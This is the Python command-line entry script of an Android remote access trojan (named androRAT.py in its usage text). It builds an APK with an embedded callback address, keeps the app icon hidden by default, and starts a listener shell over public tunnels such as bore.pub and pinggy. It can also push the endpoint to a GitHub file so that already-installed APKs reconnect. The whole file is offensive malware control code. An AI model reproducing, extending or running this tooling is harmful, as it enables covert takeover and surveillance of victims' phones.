#!/usr/bin/env python3
# -*- coding: utf-8 -*-

import argparse
import sys

from utils import (build, get_shell, stdOutput, is_valid_host,
                   is_valid_port, ensure_dirs, get_state, publish_endpoint)
from tunnel import start_tunnel, TunnelError, DEFAULT_PROVIDER, PROVIDERS


def _web_port(args):
    try:
        value = int(args.web_port)
    except (TypeError, ValueError):
        return 8787
    return value if value > 0 else None


def require_python():
    if sys.version_info < (3, 6):
        print(stdOutput("error") + "Python 3.6+ is required, found %d.%d"
              % sys.version_info[:2])
        sys.exit(1)
    # sys.stdout.reconfigure needs 3.7+; stay compatible with 3.6
    if hasattr(sys.stdout, "reconfigure"):
        sys.stdout.reconfigure(encoding="utf-8")


def _maybe_publish(args, host, port):
    """With --publish: push the session endpoint so installed APKs follow it.
    Without: print a one-line tip."""
    if args.publish:
        ok, msg = publish_endpoint(host, str(port))
        print(stdOutput("info" if ok else "error") + msg)
    else:
        print(stdOutput("info") + "Tip: add --publish to push this endpoint so "
              "already-installed APKs reconnect without a rebuild.")


def parse_args(argv=None):
    parser = argparse.ArgumentParser(
        usage="%(prog)s [--build] [--shell] [--tunnel [bore|pinggy]] [-i <IP|HOST> -p <PORT> -o <apk name>]")
    parser.add_argument('--build', help='For Building the apk', action='store_true')
    parser.add_argument('--shell', help='For getting the Interpreter', action='store_true')
    parser.add_argument('--tunnel', nargs='?', const=DEFAULT_PROVIDER, choices=sorted(PROVIDERS),
                        help='Expose the listener over a free public TCP tunnel '
                             '(bore -> bore.pub, pinggy -> free.pinggy.io over ssh)')
    parser.add_argument('--ngrok', help='(removed) ngrok support is gone; use --tunnel', action='store_true')
    parser.add_argument('-i', '--ip', metavar="<IP|HOST>", type=str,
                        help='IP address or hostname the device connects to')
    parser.add_argument('-p', '--port', metavar="<Port>", type=str,
                        help='Port (with --tunnel: the LOCAL port to forward)')
    parser.add_argument('-o', '--output', metavar="<Apk Name>", type=str, help='Enter the apk Name')
    parser.add_argument('-icon', '--icon', help='Visible Icon', action='store_true')
    parser.add_argument('--tunnel-port', metavar="<Port>", type=str, default=None,
                        help='Pin the PUBLIC tunnel port (bore only) so the endpoint '
                             'baked into the APK survives tunnel restarts')
    parser.add_argument('--tunnel-token', metavar="<Token>", type=str, default=None,
                        help='Pinggy access token (dashboard -> Manage Tokens): logs the '
                             'tunnel in as you and removes the ssh password prompt')
    parser.add_argument('--publish', action='store_true',
                        help='Push this session endpoint to tunnel_config.txt on github '
                             'so already-installed APKs reconnect without a rebuild')
    parser.add_argument('--web-port', metavar="<Port>", type=str, default="8787",
                        help='Web console port (default 8787; 0 disables)')
    parser.add_argument('--web-host', metavar="<Host>", type=str, default="127.0.0.1",
                        help='Web console bind address (default 127.0.0.1)')
    parser.add_argument('--web-token', metavar="<Token>", type=str, default=None,
                        help='Require this token for the web console (?token=... or Bearer)')
    return parser.parse_args(argv)


def main(argv=None):
    require_python()
    ensure_dirs()
    args = parse_args(argv)

    if args.ngrok:
        print(stdOutput("error") + "ngrok support has been removed. "
              "Use --tunnel bore (default) or --tunnel pinggy instead.")
        sys.exit(2)

    if not args.build and not args.shell:
        print(stdOutput("error") + "Choose --build and/or --shell")
        sys.exit(2)

    icon = True if args.icon else None

    if args.build and args.tunnel:
        local_port = args.port if args.port else "8000"
        if not is_valid_port(local_port):
            print(stdOutput("error") + "Local port must be between 1 and 65535")
            sys.exit(2)
        remote_port = None
        if args.tunnel_port:
            if not is_valid_port(args.tunnel_port):
                print(stdOutput("error") + "Public tunnel port must be between 1 and 65535")
                sys.exit(2)
            remote_port = args.tunnel_port
        try:
            tunnel = start_tunnel(args.tunnel, local_port, remote_port=remote_port,
                                  token=args.tunnel_token)
        except TunnelError as e:
            print(stdOutput("error") + str(e))
            sys.exit(1)
        print(stdOutput("info") + "\033[1mTunnel [%s] endpoint: %s:%d  ->  127.0.0.1:%s"
              % (tunnel.provider, tunnel.host, tunnel.port, local_port))
        _maybe_publish(args, tunnel.host, tunnel.port)
        try:
            get_state().update(tunnel={
                "provider": tunnel.provider,
                "host": tunnel.host,
                "port": tunnel.port,
            })
            ok = build(tunnel.host, str(tunnel.port), args.output, icon)
            if ok:
                get_shell("0.0.0.0", local_port,
                          web_port=_web_port(args), web_host=args.web_host,
                          web_token=args.web_token)
        finally:
            tunnel.stop()
        return

    if args.shell and args.tunnel:
        local_port = args.port if args.port else "8000"
        if not is_valid_port(local_port):
            print(stdOutput("error") + "Local port must be between 1 and 65535")
            sys.exit(2)
        remote_port = None
        if args.tunnel_port:
            if not is_valid_port(args.tunnel_port):
                print(stdOutput("error") + "Public tunnel port must be between 1 and 65535")
                sys.exit(2)
            remote_port = args.tunnel_port
        try:
            tunnel = start_tunnel(args.tunnel, local_port, remote_port=remote_port,
                                  token=args.tunnel_token)
        except TunnelError as e:
            print(stdOutput("error") + str(e))
            sys.exit(1)
        print(stdOutput("info") + "\033[1mTunnel [%s] endpoint: %s:%d  ->  127.0.0.1:%s"
              % (tunnel.provider, tunnel.host, tunnel.port, local_port))
        _maybe_publish(args, tunnel.host, tunnel.port)
        try:
            get_state().update(tunnel={
                "provider": tunnel.provider,
                "host": tunnel.host,
                "port": tunnel.port,
            })
            get_shell("0.0.0.0", local_port,
                      web_port=_web_port(args), web_host=args.web_host,
                      web_token=args.web_token)
        finally:
            tunnel.stop()
        return

    if args.build:
        if args.ip and args.port:
            if not (is_valid_host(args.ip)):
                print(stdOutput("error") + "Invalid IP/hostname")
                sys.exit(2)
            if not is_valid_port(args.port):
                print(stdOutput("error") + "Port must be between 1 and 65535")
                sys.exit(2)
            _maybe_publish(args, args.ip, args.port)
            if build(args.ip, args.port, args.output, icon):
                print(stdOutput("info") + "Run the interpreter with: "
                      "python3 androRAT.py --shell -i 0.0.0.0 -p %s" % args.port)
        else:
            print(stdOutput("error") + "Arguments Missing (-i and -p are required)")
            sys.exit(2)

    if args.shell:
        if args.ip and args.port:
            if not is_valid_port(args.port):
                print(stdOutput("error") + "Port must be between 1 and 65535")
                sys.exit(2)
            _maybe_publish(args, args.ip, args.port)
            get_shell(args.ip, args.port,
                      web_port=_web_port(args), web_host=args.web_host,
                      web_token=args.web_token)
        else:
            print(stdOutput("error") + "Arguments Missing (-i and -p are required)")
            sys.exit(2)


if __name__ == "__main__":
    main()
